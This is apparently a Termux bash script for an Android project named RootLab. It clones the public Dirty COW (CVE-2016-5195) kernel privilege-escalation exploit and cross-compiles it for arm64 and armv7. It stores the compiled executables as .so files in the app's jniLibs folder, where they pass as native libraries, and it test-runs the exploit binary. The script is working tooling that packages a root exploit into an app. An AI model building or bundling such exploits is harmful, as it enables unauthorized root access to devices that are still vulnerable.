#!/data/data/com.termux/files/usr/bin/bash
set -u

APP_ROOT="${1:-/sdcard/Download/RootLab}"
JNI_DIR="$APP_ROOT/app/src/main/jniLibs"
SRC_DIR="$HOME/rootlab/sources"
WORK="$HOME/rootlab/work"

rm -rf "$JNI_DIR/arm64-v8a" "$JNI_DIR/armeabi-v7a"
mkdir -p "$JNI_DIR/arm64-v8a" "$JNI_DIR/armeabi-v7a" "$SRC_DIR" "$WORK"

compile_abi() {
    local abi="$1" src="$2" out="$3" flags="${4:-}"
    local log="$WORK/cc_${abi}_$(basename "$src" .c).log"
    case "$abi" in
        arm64-v8a)
            clang -O2 -o "$out" "$src" $flags -pie -fPIE 2>"$log"
            ;;
        armeabi-v7a)
            clang --target=armv7a-linux-androideabi21 -O2 -o "$out" "$src" $flags -pie -fPIE 2>"$log"
            ;;
    esac
    if [ $? -eq 0 ] && [ -s "$out" ]; then
        echo "  OK  $abi/$(basename "$out") ($(stat -c%s "$out") bytes)"
        return 0
    else
        echo "  FAIL $abi/$(basename "$out")"
        [ -f "$log" ] && head -3 "$log" | sed 's/^/      /'
        return 1
    fi
}

echo "=== [1] hello test (both ABIs) ==="
cat > "$SRC_DIR/hello.c" << 'CEOF'
#include <stdio.h>
#include <unistd.h>
#include <sys/utsname.h>
int main(void) {
    printf("[hello] uid=%d euid=%d\n", getuid(), geteuid());
    struct utsname u;
    if (uname(&u) == 0) printf("[hello] uname: %s %s\n", u.sysname, u.release);
    FILE *f = fopen("/data/local/tmp/rootlab_hello_marker", "w");
    if (f) { fprintf(f, "uid=%d\n", getuid()); fclose(f); printf("[hello] marker written\n"); }
    return 0;
}
CEOF

compile_abi "arm64-v8a"   "$SRC_DIR/hello.c" "$JNI_DIR/arm64-v8a/libhello.so"
compile_abi "armeabi-v7a" "$SRC_DIR/hello.c" "$JNI_DIR/armeabi-v7a/libhello.so"

echo ""
echo "=== [2] Dirty COW (dcow.c + dirtycow.c) ==="
if [ ! -d "$WORK/dirtycow_repo" ]; then
    cd "$WORK"
    git clone --depth 1 https://github.com/timwr/CVE-2016-5195.git dirtycow_repo
fi

cd "$WORK/dirtycow_repo"
echo "  Repo files:"
ls -1 *.c 2>/dev/null | sed 's/^/    /'

echo ""
echo "  → arm64-v8a:"
clang -O2 -o "$JNI_DIR/arm64-v8a/libdirtycow.so" dcow.c dirtycow.c -pthread -pie -fPIE 2>"$WORK/dcow64.log"
if [ $? -eq 0 ] && [ -s "$JNI_DIR/arm64-v8a/libdirtycow.so" ]; then
    echo "  OK  arm64-v8a/libdirtycow.so ($(stat -c%s "$JNI_DIR/arm64-v8a/libdirtycow.so") bytes)"
else
    echo "  FAIL arm64"
    head -5 "$WORK/dcow64.log" | sed 's/^/      /'
fi

echo ""
echo "  → armeabi-v7a:"
clang --target=armv7a-linux-androideabi21 -O2 -o "$JNI_DIR/armeabi-v7a/libdirtycow.so" dcow.c dirtycow.c -pthread -pie -fPIE 2>"$WORK/dcow32.log"
if [ $? -eq 0 ] && [ -s "$JNI_DIR/armeabi-v7a/libdirtycow.so" ]; then
    echo "  OK  armeabi-v7a/libdirtycow.so ($(stat -c%s "$JNI_DIR/armeabi-v7a/libdirtycow.so") bytes)"
else
    echo "  FAIL armeabi-v7a"
    head -10 "$WORK/dcow32.log" | sed 's/^/      /'
fi

echo ""
echo "=== [3] Test arm64 binary on Termux (should work natively) ==="
if [ -x "$JNI_DIR/arm64-v8a/libdirtycow.so" ]; then
    echo "  Running: libdirtycow.so (no args, to see usage)"
    chmod +x "$JNI_DIR/arm64-v8a/libdirtycow.so"
    timeout 3 "$JNI_DIR/arm64-v8a/libdirtycow.so" 2>&1 | head -10 | sed 's/^/    /'
    echo "  (exit code above is expected non-zero)"
fi

echo ""
echo "=== [4] Final jniLibs layout ==="
find "$JNI_DIR" -type f -name "*.so" -exec ls -la {} \; 2>/dev/null

echo ""
echo "=== [5] Architecture check ==="
for f in "$JNI_DIR"/*/*.so; do
    [ -e "$f" ] || continue
    ARCH=$(readelf -h "$f" 2>/dev/null | grep Machine | sed 's/.*: *//')
    TYPE=$(readelf -h "$f" 2>/dev/null | grep Type | sed 's/.*: *//')
    echo "  $(basename "$(dirname "$f")")/$(basename "$f"):"
    echo "    arch=$ARCH, type=$TYPE"
done

echo ""
echo "=== Done ==="
